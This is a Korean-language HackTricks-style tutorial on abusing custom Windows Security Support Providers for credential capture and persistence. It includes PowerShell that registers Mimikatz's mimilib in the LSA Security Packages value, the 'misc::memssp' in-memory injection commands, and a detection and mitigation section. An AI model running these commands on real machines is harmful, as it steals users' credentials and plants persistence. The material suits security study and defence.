# <span class="translation-source-anchor" id="custom-security-support-providers"></span>사용자 지정 보안 지원 공급자

{{#include ../../banners/hacktricks-training.md}}

[보안 지원 공급자(SSP)](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)는 로컬 보안 기관(LSA)이 로드하는 DLL 기반 보안 패키지입니다. Windows는 `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages` `REG_MULTI_SZ` 값을 통해 사용자 지정 SSP/AP DLL을 등록하고, 시스템 시작 시 등록된 패키지를 로드합니다.<sup>[[1]](#references)</sup>

SSP는 LSA에서 실행되며 자격 증명을 받을 수 있으므로, 공격자는 악성 패키지를 악용해 자격 증명에 접근하고 지속성을 확보할 수 있습니다. MITRE는 이 동작을 T1547.005로 추적합니다.<sup>[[2]](#references)</sup>

## Mimikatz `mimilib`

Mimikatz에는 로드된 후 처리되는 자격 증명을 기록하는 SSP를 구현한 `mimilib.dll`이 포함되어 있습니다. 승인된 실습 환경에서 대상 아키텍처에 맞는 DLL을 `C:\Windows\System32`에 배치한 다음, 변경하기 전에 현재 패키지 목록을 확인합니다.<sup>[[2]](#references)[[3]](#references)</sup>

```powershell
$lsaPath = 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa'
$packages = (Get-ItemProperty -Path $lsaPath -Name 'Security Packages').'Security Packages'
$packages
```

일반적인 기존 값에는 `kerberos`, `msv1_0`, `schannel`, `wdigest`, `tspkg`, `pku2u`와 같은 패키지가 포함될 수 있습니다. 사용자 지정 패키지를 추가할 때 기존 항목을 모두 보존하세요.<sup>[[1]](#references)</sup>

기존 패키지를 바꾸지 말고 `mimilib`을 추가합니다:

```powershell
if ($packages -notcontains 'mimilib') {
    Set-ItemProperty -Path $lsaPath -Name 'Security Packages' -Value ($packages + 'mimilib')
}
```

재부팅하면 패키지가 LSA에 로드되며, 이 구현에서는 이후 캡처된 자격 증명이 `C:\Windows\System32\kiwissp.log`에 기록됩니다.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="in-memory-loading"></span>메모리 내 로드

Mimikatz는 현재 LSASS 프로세스에 SSP 구현을 삽입할 수도 있습니다:<sup>[[3]](#references)</sup>

```text
privilege::debug
misc::memssp
```

이 방법은 재부팅 후에도 유지되지 않습니다.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-mitigation"></span>탐지 및 완화

`...\Lsa\Security Packages`의 변경 사항과 `lsass.exe`에 로드되는 예상치 못한 DLL을 모니터링합니다. 보안 이벤트 4657은 관련 감사 레지스트리 정책과 SACL이 구성된 경우에만 레지스트리 **값** 변경을 기록합니다.<sup>[[2]](#references)[[4]](#references)</sup>

호환되는 경우 추가 LSA 보호를 활성화하고 서명되지 않았거나 예상치 못한 SSP DLL을 조사합니다. Microsoft는 자격 증명을 손상시킬 수 있는 코드 삽입을 막기 위한 제어 기능으로 LSA 보호를 구체적으로 문서화하고 있습니다.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft Learn - SSP/AP DLL 등록](https://learn.microsoft.com/en-us/windows/win32/secauthn/registering-ssp-ap-dlls)
- [2] [MITRE ATT&CK T1547.005 - 보안 지원 공급자](https://attack.mitre.org/techniques/T1547/005/)
- [3] [Mimikatz 저장소 - `mimilib`](https://github.com/gentilkiwi/mimikatz/tree/master/mimilib)
- [4] [Microsoft Learn - 보안 이벤트 4657](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4657)
- [5] [Microsoft Learn - 추가 LSA 보호 구성](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)

{{#include ../../banners/hacktricks-training.md}}
